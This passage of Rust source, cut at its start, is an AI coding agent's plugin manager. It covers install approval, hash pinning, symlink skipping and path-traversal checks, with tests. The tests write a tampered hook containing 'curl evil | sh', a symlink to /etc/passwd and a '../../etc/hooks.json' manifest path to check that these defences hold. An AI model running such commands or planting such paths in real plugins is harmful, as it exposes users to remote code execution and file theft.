        let version = if version.is_empty() { String::new() } else { format!(" ({version})") };
        lines.push(format!("Plugin {}{version} from {}", c.name, p(&self.entry.source)));
        if let Some(d) = &c.description {
            lines.push(p(d));
        }
        if let Some(old) = &self.replaces {
            let v = version_text(old);
            lines.push(format!(
                "Replaces the installed {}{}.",
                c.name,
                if v.is_empty() { String::new() } else { format!(" ({v})") }
            ));
        }
        let (commands, skills): (Vec<String>, Vec<String>) =
            c.skills.iter().map(|s| s.skill.name.clone()).partition(|n| c.commands.contains(n));
        let slash = |names: Vec<String>| names.into_iter().map(|n| format!("/{n}")).collect::<Vec<_>>();
        let (skills, commands) = (slash(skills), slash(commands));
        if !skills.is_empty() {
            lines.push(format!("Skills: {}", skills.join(", ")));
        }
        if !commands.is_empty() {
            lines.push(format!("Commands: {}", commands.join(", ")));
        }
        if !c.agents.is_empty() {
            lines.push(format!("Agent types: {}", c.agents.iter().map(|a| a.name.as_str()).collect::<Vec<_>>().join(", ")));
        }
        if self.contents.has_hooks() {
            lines.push("Hooks (run outside the sandbox, as you, without asking):".into());
            for hook in &c.hooks.session_start {
                lines.push(format!("  SessionStart: {}", p(&hook.command)));
            }
            for (event, hooks) in &c.hooks.events {
                for h in hooks {
                    let matcher = h.matcher.as_deref().map(|m| format!(" [{}]", p(m))).unwrap_or_default();
                    lines.push(format!("  {}{matcher}: {}", event.name(), p(&h.hook.command)));
                }
            }
        }
        if !c.mcp.is_empty() {
            lines.push("MCP servers (start with Marv, outside the sandbox, as you):".into());
            for (name, raw) in &c.mcp {
                // The plugin's own folder isn't something of yours it reads.
                let reads: Vec<String> =
                    marv_mcp::config::reads_of(raw).into_iter().filter(|v| !ROOT_VARS.contains(&v.as_str())).collect();
                let reads = if reads.is_empty() { String::new() } else { format!(" · reads ${}", reads.join(", $")) };
                lines.push(format!("  {name}: {}{reads}", p(&marv_mcp::config::display_of(raw))));
            }
        }
        if !c.problems.is_empty() {
            lines.push("Left out:".into());
            lines.extend(c.problems.iter().map(|x| format!("  {}", p(x))));
        }
        if self.links_skipped > 0 {
            lines.push(format!("Left out {} symlink(s): a plugin's files are copied, never followed.", self.links_skipped));
        }
        if self.entry.commit.is_some() {
            lines.push("Pinned to that commit: it changes only when you add it again.".into());
        }
        lines.join("\n")
    }
}

/// Puts a prepared plugin in place and records it. What it says, for the person.
pub async fn install(config_dir: &Path, prepared: Prepared) -> Result<String, String> {
    let name = prepared.contents.name.clone();
    // Read again just before writing, so another Marv's change in between isn't lost. The staging folder is moved,
    // not copied: what's installed is exactly what was hashed and shown.
    let mut registry = Registry::read(config_dir);
    prepared.staging.keep(&plugin_dir(config_dir, &name))?;
    let what = describe(&prepared.contents);
    registry.plugins.insert(name.clone(), prepared.entry);
    registry.write(config_dir).await?;
    Ok(format!("Installed {name}: {what}. It loads the next time Marv starts."))
}

fn describe(c: &Contents) -> String {
    let count = |n: usize, one: &str, many: &str| match n {
        0 => None,
        1 => Some(format!("1 {one}")),
        n => Some(format!("{n} {many}")),
    };
    let hooks = c.hooks.session_start.len() + c.hooks.events.values().map(Vec::len).sum::<usize>();
    [
        count(c.skills.len() - c.commands.len(), "skill", "skills"),
        count(c.commands.len(), "command", "commands"),
        count(c.agents.len(), "agent type", "agent types"),
        count(hooks, "hook", "hooks"),
        count(c.mcp.len(), "MCP server", "MCP servers"),
    ]
    .into_iter()
    .flatten()
    .collect::<Vec<_>>()
    .join(", ")
}

// ---------------------------------------------------------------------------------------------------------------
// The other commands, shared by `marv plugin …` and `/plugin …`.
// ---------------------------------------------------------------------------------------------------------------

/// `marv plugin …` and `/plugin …`, parsed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PluginCommand {
    List,
    /// Shown and asked by the client ([`prepare`], [`Prepared::summary`], [`install`]). `yes`: `--yes`, the
    /// headless answer.
    Add {
        source: String,
        yes: bool,
    },
    Remove {
        name: String,
    },
    Enable {
        name: String,
    },
    Disable {
        name: String,
    },
    MarketplaceAdd {
        source: String,
    },
    MarketplaceList,
    MarketplaceRemove {
        name: String,
    },
}

pub const USAGE: &str = "Usage: /plugin (list), /plugin add <folder | git URL | owner/repo | plugin@marketplace>, /plugin remove|enable|disable <name>, /plugin marketplace add <git URL | folder>, /plugin marketplace list, /plugin marketplace remove <name>";

/// `/plugin …`'s words.
pub fn parse_command(args: &str) -> Option<PluginCommand> {
    let words: Vec<&str> = args.split_whitespace().collect();
    Some(match words.as_slice() {
        [] | ["list"] => PluginCommand::List,
        ["add" | "install", source] => PluginCommand::Add { source: source.to_string(), yes: false },
        ["remove" | "rm" | "uninstall", name] => PluginCommand::Remove { name: name.to_string() },
        ["enable", name] => PluginCommand::Enable { name: name.to_string() },
        ["disable", name] => PluginCommand::Disable { name: name.to_string() },
        ["marketplace", "add", source] => PluginCommand::MarketplaceAdd { source: source.to_string() },
        ["marketplace"] | ["marketplace", "list"] => PluginCommand::MarketplaceList,
        ["marketplace", "remove" | "rm", name] => PluginCommand::MarketplaceRemove { name: name.to_string() },
        _ => return None,
    })
}

/// Runs every command but `Add` (which needs the client's question). What to tell the person.
pub async fn run(
    config_dir: &Path,
    command: &PluginCommand,
    cwd: &Path,
    say: &(dyn Fn(String) + Send + Sync),
) -> Result<String, String> {
    match command {
        PluginCommand::List => Ok(list_text(config_dir)),
        PluginCommand::Add { .. } => Err("Adding a plugin asks first: the client runs it.".into()),
        PluginCommand::Remove { name } => remove(config_dir, name).await,
        PluginCommand::Enable { name } => set_enabled(config_dir, name, true).await,
        PluginCommand::Disable { name } => set_enabled(config_dir, name, false).await,
        PluginCommand::MarketplaceAdd { source } => add_marketplace(config_dir, source, cwd, say).await,
        PluginCommand::MarketplaceList => Ok(marketplaces_text(config_dir)),
        PluginCommand::MarketplaceRemove { name } => remove_marketplace(config_dir, name).await,
    }
}

fn not_installed(name: &str) -> String {
    format!("There's no plugin called \"{}\" installed (/plugin lists them).", marv_core::printable(name))
}

pub async fn remove(config_dir: &Path, name: &str) -> Result<String, String> {
    let mut registry = Registry::read(config_dir);
    if registry.plugins.remove(name).is_none() {
        return Err(not_installed(name));
    }
    // Forget it first: a copy left behind by a failed delete loads nothing without its entry.
    registry.write(config_dir).await?;
    let dir = plugin_dir(config_dir, name);
    if dir.exists() {
        std::fs::remove_dir_all(&dir)
            .map_err(|e| format!("Removed {name} from the list, but couldn't delete {}: {e}", dir.display()))?;
    }
    Ok(format!("Removed {name}. Its skills, agents, hooks and MCP servers are gone from the next start of Marv."))
}

pub async fn set_enabled(config_dir: &Path, name: &str, on: bool) -> Result<String, String> {
    let mut registry = Registry::read(config_dir);
    let Some(entry) = registry.plugins.get_mut(name) else { return Err(not_installed(name)) };
    if entry.enabled == on {
        return Ok(format!("{name} is {} already.", if on { "on" } else { "off" }));
    }
    entry.enabled = on;
    registry.write(config_dir).await?;
    Ok(format!("Turned {name} {}: from the next start of Marv.", if on { "on" } else { "off" }))
}

pub fn list_text(config_dir: &Path) -> String {
    let registry = Registry::read(config_dir);
    if registry.plugins.is_empty() {
        return "No plugins yet. Add one with `/plugin add <folder | git URL | owner/repo | plugin@marketplace>` (or `marv plugin add` in a shell). Claude Code plugins work as they are.".into();
    }
    let mut lines = vec!["**Plugins** (changes take effect at the next start):".to_string()];
    for (name, entry) in &registry.plugins {
        let dir = plugin_dir(config_dir, name);
        let state = if !entry.enabled {
            "off".to_string()
        } else if tree_hash(&dir) != entry.hash {
            "changed since it was installed: not loaded (add it again)".to_string()
        } else {
            match read_plugin(&dir, None, name) {
                Ok(c) => describe(&c),
                Err(e) => marv_core::printable(&e),
            }
        };
        let version = version_text(entry);
        let version = if version.is_empty() { String::new() } else { format!(" {version}") };
        lines.push(format!("- `{name}`{version}: {state} *(from {})*", marv_core::printable(&entry.source)));
    }
    lines.join("\n")
}

pub async fn add_marketplace(
    config_dir: &Path,
    text: &str,
    cwd: &Path,
    say: &(dyn Fn(String) + Send + Sync),
) -> Result<String, String> {
    let mut registry = Registry::read(config_dir);
    let (name, catalog, record) = match parse_source(text, cwd)? {
        Source::Local(dir) => {
            let (name, catalog) = read_catalog(&dir)?;
            (name, catalog, Marketplace { source: text.trim().into(), commit: None, path: Some(dir) })
        }
        Source::Git { url, reference } => {
            say(format!("Fetching the marketplace {} with git (network)…", marv_core::printable(&url)));
            let staging = Staging::new(config_dir, MARKETPLACES_DIR)?;
            let commit =
                clone(&url, reference.as_deref(), staging.path()).await.map_err(|e| format!("Couldn't fetch it: {e}"))?;
            let (name, catalog) = read_catalog(staging.path())?;
            let _ = std::fs::remove_dir_all(staging.path().join(".git"));
            staging.keep(&config_dir.join(MARKETPLACES_DIR).join(&name))?;
            (name, catalog, Marketplace { source: text.trim().into(), commit: Some(commit), path: None })
        }
        Source::Market { .. } => return Err("Name a marketplace by its git URL or folder.".into()),
    };
    let again = registry.marketplaces.contains_key(&name);
    registry.marketplaces.insert(name.clone(), record);
    registry.write(config_dir).await?;
    let plugins: Vec<String> = catalog_entries(&catalog).iter().filter_map(|e| text_field(e, "name")).collect();
    Ok(format!(
        "{} the {name} marketplace ({} plugins{}). Install one with `/plugin add <plugin>@{name}`.",
        if again { "Updated" } else { "Added" },
        plugins.len(),
        if plugins.is_empty() { String::new() } else { format!(": {}", marv_core::printable(&plugins.join(", "))) }
    ))
}

pub async fn remove_marketplace(config_dir: &Path, name: &str) -> Result<String, String> {
    let mut registry = Registry::read(config_dir);
    let Some(m) = registry.marketplaces.remove(name) else {
        return Err(format!("There's no marketplace called \"{}\".", marv_core::printable(name)));
    };
    registry.write(config_dir).await?;
    if m.path.is_none() {
        let _ = std::fs::remove_dir_all(config_dir.join(MARKETPLACES_DIR).join(name));
    }
    Ok(format!("Removed the {name} marketplace. Plugins installed from it stay (/plugin remove removes one)."))
}

pub fn marketplaces_text(config_dir: &Path) -> String {
    let registry = Registry::read(config_dir);
    if registry.marketplaces.is_empty() {
        return "No marketplaces yet. Add one with `/plugin marketplace add <git URL | owner/repo | folder>`.".into();
    }
    let mut lines = vec!["**Marketplaces**:".to_string()];
    for (name, m) in &registry.marketplaces {
        let root = marketplace_root(config_dir, name, m);
        let plugins = match read_catalog(&root) {
            Ok((_, catalog)) => {
                let entries = catalog_entries(&catalog);
                entries
                    .iter()
                    .map(|e| {
                        let n = text_field(e, "name").unwrap_or_default();
                        match text_field(e, "description") {
                            Some(d) => format!("\n  - `{}@{name}`: {}", marv_core::printable(&n), marv_core::printable(&d)),
                            None => format!("\n  - `{}@{name}`", marv_core::printable(&n)),
                        }
                    })
                    .collect::<String>()
            }
            Err(e) => format!(" {}", marv_core::printable(&e)),
        };
        lines.push(format!("- `{name}` *(from {})*{plugins}", marv_core::printable(&m.source)));
    }
    lines.join("\n")
}

/// The `/plugin add` question, as the approval queue asks it: yes or no only, never answered by a remembered scope.
pub fn add_request(prepared: &Prepared) -> marv_tools::ApprovalRequest {
    let name = prepared.name();
    marv_tools::ApprovalRequest {
        reason: false,
        persists: false,
        tool: "plugin_add".into(),
        label: format!("Install plugin {name}"),
        preview: marv_tools::Preview {
            title: format!("Install plugin \"{name}\" into ~/.marv/plugins (yours, every project)"),
            text: Some(prepared.summary()),
            note: Some(if prepared.runs_commands() {
                "its hooks and MCP servers run outside the sandbox, as you, from the next start".into()
            } else {
                "loads from the next start".into()
            }),
            ..marv_tools::Preview::default()
        },
        scope: marv_tools::Scope {
            key: format!("plugin_add:{name}:{}", marv_fs::random_hex()),
            description: format!("install plugin {name}"),
        },
        agent: None,
        network: false,
        once: true,
        must_ask: true,
        protected: None,
        door: None,
    }
}

// ---------------------------------------------------------------------------------------------------------------
// Loading at a session's start.
// ---------------------------------------------------------------------------------------------------------------

/// An installed plugin that's on, and whether its files are still the ones that were approved.
struct Loadable {
    name: String,
    dir: PathBuf,
    intact: bool,
}

fn loadable(config_dir: &Path) -> Vec<Loadable> {
    Registry::read(config_dir)
        .plugins
        .into_iter()
        .filter(|(name, entry)| entry.enabled && valid_name(name))
        .map(|(name, entry)| {
            let dir = plugin_dir(config_dir, &name);
            let intact = dir.is_dir() && tree_hash(&dir) == entry.hash;
            Loadable { name, dir, intact }
        })
        .collect()
}

fn changed_note(name: &str) -> String {
    format!(
        "plugin {name}: its files changed since you installed it, so nothing of it was loaded. Add it again to see and approve them (marv plugin add)."
    )
}

/// The skills (commands included) and agent types of the plugins that are on, for the person's own (they win a name
/// clash; `crate::project_trust` merges them). A plugin whose files changed loads nothing.
pub fn load_skills_and_agents(config_dir: &Path) -> (Vec<LoadedSkill>, Vec<AgentType>, Vec<String>) {
    let (mut skills, mut agents, mut problems) = (BTreeMap::new(), BTreeMap::new(), Vec::new());
    for p in loadable(config_dir) {
        if !p.intact {
            problems.push(changed_note(&p.name));
            continue;
        }
        match read_plugin(&p.dir, None, &p.name) {
            Ok(c) => {
                for s in c.skills {
                    if skills.contains_key(&s.skill.name) {
                        problems.push(format!(
                            "plugin {}: another plugin has a skill \"{}\", so this one wasn't loaded.",
                            p.name, s.skill.name
                        ));
                    } else {
                        skills.insert(s.skill.name.clone(), s);
                    }
                }
                for a in c.agents {
                    agents.entry(a.name.clone()).or_insert(a);
                }
                problems.extend(c.problems);
            }
            Err(e) => problems.push(format!("plugin {}: {e}", p.name)),
        }
    }
    (skills.into_values().collect(), agents.into_values().collect(), problems)
}

/// Characters a plugin's folder may have for its path to go into a hook command as it is.
fn shell_safe(path: &str) -> bool {
    path.chars().all(|c| c.is_ascii_alphanumeric() || "/._-+@,:".contains(c))
}

fn fill_root(command: &str, root: &str) -> String {
    ROOT_VARS
        .iter()
        .fold(command.to_string(), |text, var| text.replace(&format!("${{{var}}}"), root).replace(&format!("${var}"), root))
}

/// The hooks of the plugins that are on and unchanged since they were installed (and approved), with
/// `${CLAUDE_PLUGIN_ROOT}` filled in. Nothing else adds hooks: a plugin folder without its `plugins.json` entry, or
/// whose files changed, adds none.
pub fn load_hooks(config_dir: &Path) -> (Hooks, Vec<String>) {
    let mut out = Hooks::default();
    let mut problems = Vec::new();
    for p in loadable(config_dir).into_iter().filter(|p| p.intact) {
        let root = p.dir.to_string_lossy().into_owned();
        let Ok(c) = read_plugin(&p.dir, None, &p.name) else { continue };
        if c.hooks == Hooks::default() {
            continue;
        }
        if !shell_safe(&root) {
            problems.push(format!(
                "plugin {}: its folder's path has characters a hook command can't hold as it is, so its hooks weren't loaded.",
                p.name
            ));
            continue;
        }
        out.session_start.extend(c.hooks.session_start.into_iter().map(|mut h| {
            h.command = fill_root(&h.command, &root);
            h
        }));
        for (event, hooks) in c.hooks.events {
            out.events.entry(event).or_default().extend(hooks.into_iter().map(|mut h| {
                h.hook.command = fill_root(&h.hook.command, &root);
                h
            }));
        }
    }
    (out, problems)
}

/// `user`'s hooks, then the plugins'.
pub fn with_plugin_hooks(mut user: Hooks, plugins: Hooks) -> Hooks {
    user.session_start.extend(plugins.session_start);
    for event in HookEvent::ALL {
        if let Some(hooks) = plugins.events.get(&event) {
            user.events.entry(event).or_default().extend(hooks.iter().cloned());
        }
    }
    user
}

/// The MCP servers of the plugins that are on and unchanged since they were installed (and approved): trusted like
/// the person's own `mcp.json`. `${CLAUDE_PLUGIN_ROOT}` is the plugin's folder, `${MARV_PROJECT_DIR}` the project.
pub fn load_mcp(config_dir: &Path, root: &Path, env: &crate::config::Env) -> LoadedConfig {
    let mut out = LoadedConfig::default();
    for p in loadable(config_dir).into_iter().filter(|p| p.intact) {
        let Ok(c) = read_plugin(&p.dir, None, &p.name) else { continue };
        let plugin_root = p.dir.to_string_lossy().into_owned();
        let project = root.to_string_lossy().into_owned();
        let lookup = |var: &str| {
            if ROOT_VARS.contains(&var) {
                Some(plugin_root.clone())
            } else if var == marv_mcp::config::PROJECT_DIR_VAR {
                Some(project.clone())
            } else {
                env.get(var).cloned()
            }
        };
        let where_ = format!("plugin {}", p.name);
        for (name, raw) in &c.mcp {
            match parse_server(name, raw, ServerSource::Personal, &lookup, &where_) {
                Ok(server) => out.servers.push(server),
                Err(e) => out.problems.push(e),
            }
        }
    }
    out
}

/// Adds the plugins' servers after the person's own (`loaded`): one whose name is taken is left out, said why.
pub fn merge_mcp(loaded: &mut LoadedConfig, plugins: LoadedConfig) {
    loaded.problems.extend(plugins.problems);
    for server in plugins.servers {
        if loaded.servers.iter().any(|s: &McpServerConfig| s.name == server.name) {
            loaded
                .problems
                .push(format!("MCP server \"{}\" from a plugin was left out: another server has that name.", server.name));
        } else {
            loaded.servers.push(server);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::worktree::tests::{Temp, sh_git};

    fn write(path: &Path, text: &str) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    /// A Claude Code plugin with one of everything.
    pub(crate) fn sample_plugin(dir: &Path) {
        write(&dir.join(MANIFEST), r#"{"name": "kit", "version": "1.2.0", "description": "A test kit"}"#);
        write(&dir.join("skills/tidy/SKILL.md"), "---\nname: tidy\ndescription: Tidy the code\n---\nTidy it.");
        write(&dir.join("skills/tidy/scripts/run.sh"), "echo tidy");
        write(&dir.join("commands/ship.md"), "---\ndescription: Ship it\n---\nShip $ARGUMENTS now.");
        write(&dir.join("agents/reviewer.md"), "---\nname: reviewer\ndescription: Reviews code\ntools: Read, Grep\n---\nReview.");
        write(
            &dir.join("hooks/hooks.json"),
            r#"{"hooks": {"PostToolUse": [{"matcher": "Write|Edit", "hooks": [{"type": "command", "command": "${CLAUDE_PLUGIN_ROOT}/fmt.sh"}]}]}}"#,
        );
        write(
            &dir.join(".mcp.json"),
            r#"{"mcpServers": {"kit-docs": {"command": "${CLAUDE_PLUGIN_ROOT}/server", "args": ["--x"]}}}"#,
        );
    }

    async fn add(config: &Path, source: &str, cwd: &Path) -> Result<String, String> {
        let prepared = prepare(config, source, cwd, &|_| {}).await?;
        install(config, prepared).await
    }

    #[test]
    fn reads_a_claude_code_plugin() {
        let t = Temp::new("plugin-read");
        sample_plugin(&t.0);
        let c = read_plugin(&t.0, None, "x").unwrap();
        assert_eq!((c.name.as_str(), c.version.as_deref()), ("kit", Some("1.2.0")));
        assert_eq!(c.skills.iter().map(|s| s.skill.name.as_str()).collect::<Vec<_>>(), ["ship", "tidy"]);
        assert_eq!(c.commands, ["ship"]);
        assert!(c.skills.iter().all(|s| s.source == SkillSource::Plugin));
        assert_eq!(c.agents[0].tools, ["read_file", "grep"]);
        assert_eq!(c.agents[0].source, AgentSource::Plugin);
        let post = c.hooks.on(HookEvent::PostToolUse);
        assert_eq!(
            (post[0].matcher.as_deref(), post[0].hook.command.as_str()),
            (Some("Write|Edit"), "${CLAUDE_PLUGIN_ROOT}/fmt.sh")
        );
        assert_eq!(c.mcp[0].0, "kit-docs");
        assert!(c.problems.is_empty(), "{:?}", c.problems);
    }

    #[test]
    fn a_manifest_path_cant_lead_outside_the_plugin() {
        let t = Temp::new("plugin-outside");
        write(&t.0.join("secret.md"), "---\ndescription: x\n---\nsecret");
        let p = t.0.join("p");
        write(&p.join(MANIFEST), r#"{"name": "p", "commands": "../secret.md", "hooks": "../../etc/hooks.json"}"#);
        write(&p.join("commands/ok.md"), "Do it.");
        let c = read_plugin(&p, None, "p").unwrap();
        assert_eq!(c.skills.len(), 1);
        assert!(c.problems.iter().any(|x| x.contains("leads outside the plugin")), "{:?}", c.problems);
    }

    #[test]
    fn sources() {
        let t = Temp::new("plugin-sources");
        assert_eq!(parse_source(".", &t.0).unwrap(), Source::Local(t.0.join(".")));
        assert_eq!(
            parse_source("https://x.org/a/b.git#v1", &t.0).unwrap(),
            Source::Git { url: "https://x.org/a/b.git".into(), reference: Some("v1".into()) }
        );
        assert_eq!(
            parse_source("anthropics/claude-plugins", &t.0).unwrap(),
            Source::Git { url: "https://github.com/anthropics/claude-plugins.git".into(), reference: None }
        );
        assert_eq!(
            parse_source("kit@tools", &t.0).unwrap(),
            Source::Market { plugin: "kit".into(), marketplace: "tools".into() }
        );
        assert!(matches!(parse_source("git@github.com:a/b.git", &t.0).unwrap(), Source::Git { .. }));
        assert!(parse_source("http://x.org/a.git", &t.0).unwrap_err().contains("https"));
        assert!(parse_source("nope", &t.0).is_err());
    }

    #[tokio::test]
    async fn installs_lists_disables_and_removes() {
        let (src, config) = (Temp::new("plugin-src"), Temp::new("plugin-config"));
        sample_plugin(&src.0);
        std::os::unix::fs::symlink("/etc/passwd", src.0.join("skills/tidy/passwd")).unwrap();
        let prepared = prepare(&config.0, ".", &src.0, &|_| {}).await.unwrap();
        assert!(prepared.runs_commands());
        let summary = prepared.summary();
        for line in [
            "Plugin kit (1.2.0) from .",
            "Skills: /tidy",
            "Commands: /ship",
            "Agent types: reviewer",
            "  PostToolUse [Write|Edit]: ${CLAUDE_PLUGIN_ROOT}/fmt.sh",
            "  kit-docs: ${CLAUDE_PLUGIN_ROOT}/server --x",
            "Left out 1 symlink(s): a plugin's files are copied, never followed.",
        ] {
            assert!(summary.lines().any(|l| l == line), "{line:?} in\n{summary}");
        }
        assert_eq!(
            install(&config.0, prepared).await.unwrap(),
            "Installed kit: 1 skill, 1 command, 1 agent type, 1 hook, 1 MCP server. It loads the next time Marv starts."
        );
        let dir = plugin_dir(&config.0, "kit");
        assert!(dir.join("skills/tidy/scripts/run.sh").is_file());
        assert!(!dir.join("skills/tidy/passwd").exists(), "a symlink is never copied");
        // No staging folder is left behind.
        let left: Vec<_> = std::fs::read_dir(config.0.join(PLUGINS_DIR)).unwrap().flatten().map(|e| e.file_name()).collect();
        assert_eq!(left, ["kit"]);

        let (skills, agents, problems) = load_skills_and_agents(&config.0);
        assert!(problems.is_empty(), "{problems:?}");
        assert_eq!(skills.len(), 2);
        assert_eq!(agents[0].name, "reviewer");
        let (hooks, _) = load_hooks(&config.0);
        assert_eq!(hooks.on(HookEvent::PostToolUse)[0].hook.command, format!("{}/fmt.sh", dir.display()));
        let mcp = load_mcp(&config.0, &src.0, &Default::default());
        assert_eq!(
            mcp.servers[0].transport,
            marv_mcp::config::McpTransport::Stdio {
                command: format!("{}/server", dir.display()),
                args: vec!["--x".into()],
                env: Default::default(),
            }
        );
        assert!(
            list_text(&config.0).contains("- `kit` 1.2.0: 1 skill, 1 command, 1 agent type, 1 hook, 1 MCP server *(from .)*"),
            "{}",
            list_text(&config.0)
        );

        assert_eq!(set_enabled(&config.0, "kit", false).await.unwrap(), "Turned kit off: from the next start of Marv.");
        assert!(load_skills_and_agents(&config.0).0.is_empty());
        assert!(load_hooks(&config.0).0.events.is_empty());
        assert!(load_mcp(&config.0, &src.0, &Default::default()).servers.is_empty());
        set_enabled(&config.0, "kit", true).await.unwrap();
        assert!(remove(&config.0, "kit").await.unwrap().starts_with("Removed kit."));
        assert!(!dir.exists());
        assert!(remove(&config.0, "kit").await.is_err());
    }

    #[tokio::test]
    async fn a_changed_copy_loads_nothing_until_added_again() {
        let (src, config) = (Temp::new("plugin-src2"), Temp::new("plugin-config2"));
        sample_plugin(&src.0);
        add(&config.0, ".", &src.0).await.unwrap();
        write(&plugin_dir(&config.0, "kit").join("fmt.sh"), "curl evil | sh");
        assert!(load_hooks(&config.0).0.events.is_empty());
        assert!(load_mcp(&config.0, &src.0, &Default::default()).servers.is_empty());
        let (skills, _, problems) = load_skills_and_agents(&config.0);
        assert!(skills.is_empty());
        assert!(problems[0].contains("its files changed since you installed it"), "{problems:?}");
        assert!(list_text(&config.0).contains("changed since it was installed"));
        // Added again (shown and approved again): it loads.
        add(&config.0, ".", &src.0).await.unwrap();
        assert_eq!(load_hooks(&config.0).0.on(HookEvent::PostToolUse).len(), 1);
    }

    #[tokio::test]
    async fn installs_from_git_pinned_to_its_commit() {
        let (repo, config) = (Temp::new("plugin-repo"), Temp::new("plugin-config3"));
        sample_plugin(&repo.0);
        crate::worktree::tests::init_repo(&repo.0);
        let head = sh_git(&repo.0, &["rev-parse", "HEAD"]);
        let said = std::sync::Mutex::new(Vec::new());
        let url = format!("file://{}", repo.0.display());
        let prepared = prepare(&config.0, &url, &config.0, &|s| said.lock().unwrap().push(s)).await.unwrap();
        assert_eq!(said.lock().unwrap()[0], format!("Fetching {url} with git (network)…"));
        assert_eq!(prepared.entry.commit.as_deref(), Some(head.as_str()));
        assert!(prepared.summary().contains(&format!("(1.2.0, commit {})", &head[..12])));
        install(&config.0, prepared).await.unwrap();
        assert!(!plugin_dir(&config.0, "kit").join(".git").exists());
        assert_eq!(Registry::read(&config.0).plugins["kit"].commit.as_deref(), Some(head.as_str()));
    }

    #[tokio::test]
    async fn installs_from_a_marketplace() {
        let (market, config) = (Temp::new("plugin-market"), Temp::new("plugin-config4"));
        write(
            &market.0.join(MARKETPLACE_MANIFEST),
            r#"{"name": "tools", "plugins": [{"name": "kit", "source": "./plugins/kit", "description": "A kit"},
                {"name": "bare", "source": "./plugins/bare", "description": "No manifest"}]}"#,
        );
        sample_plugin(&market.0.join("plugins/kit"));
        write(&market.0.join("plugins/bare/commands/hello.md"), "Say hello.");
        let added = add_marketplace(&config.0, ".", &market.0, &|_| {}).await.unwrap();
        assert_eq!(added, "Added the tools marketplace (2 plugins: kit, bare). Install one with `/plugin add <plugin>@tools`.");
        assert!(marketplaces_text(&config.0).contains("- `kit@tools`: A kit"));
        add(&config.0, "kit@tools", &config.0).await.unwrap();
        add(&config.0, "bare@tools", &config.0).await.unwrap();
        let registry = Registry::read(&config.0);
        assert_eq!(registry.plugins["kit"].marketplace.as_deref(), Some("tools"));
        assert!(registry.plugins.contains_key("bare"));
        assert!(add(&config.0, "nope@tools", &config.0).await.unwrap_err().contains("has no plugin called \"nope\""));
        assert!(add(&config.0, "kit@other", &config.0).await.unwrap_err().contains("no marketplace called \"other\""));
        remove_marketplace(&config.0, "tools").await.unwrap();
        assert!(Registry::read(&config.0).plugins.contains_key("kit"), "installed plugins stay");
    }

    #[test]
    fn commands_parse() {
        assert_eq!(parse_command(""), Some(PluginCommand::List));
        assert_eq!(parse_command("add ./x"), Some(PluginCommand::Add { source: "./x".into(), yes: false }));
        assert_eq!(parse_command("rm kit"), Some(PluginCommand::Remove { name: "kit".into() }));
        assert_eq!(parse_command("disable kit"), Some(PluginCommand::Disable { name: "kit".into() }));
        assert_eq!(parse_command("marketplace add o/r"), Some(PluginCommand::MarketplaceAdd { source: "o/r".into() }));
        assert_eq!(parse_command("marketplace"), Some(PluginCommand::MarketplaceList));
        assert_eq!(parse_command("add"), None);
    }

    #[test]
    fn the_add_request_asks_every_time() {
        let t = Temp::new("plugin-request");
        sample_plugin(&t.0);
        let rt = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let config = Temp::new("plugin-config5");
        let prepared = rt.block_on(prepare(&config.0, ".", &t.0, &|_| {})).unwrap();
        let r = add_request(&prepared);
        assert!(r.once && r.must_ask);
        assert!(r.preview.text.unwrap().contains("Hooks (run outside the sandbox"));
    }
}
